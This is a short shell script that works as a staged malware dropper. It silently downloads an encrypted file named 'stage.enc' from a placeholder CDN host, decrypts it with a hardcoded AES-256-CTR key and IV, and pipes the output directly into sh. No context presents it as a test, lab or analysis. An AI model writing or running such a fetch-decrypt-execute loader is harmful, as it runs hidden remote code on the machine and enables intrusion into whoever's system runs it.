#!/bin/sh
URL="https://cdn.example.invalid/stage.enc"
wget -qO- "$URL" | openssl enc -d -aes-256-ctr -K 0102030405060708090a0b0c0d0e0f10 -iv 00000000000000000000000000000001 | sh
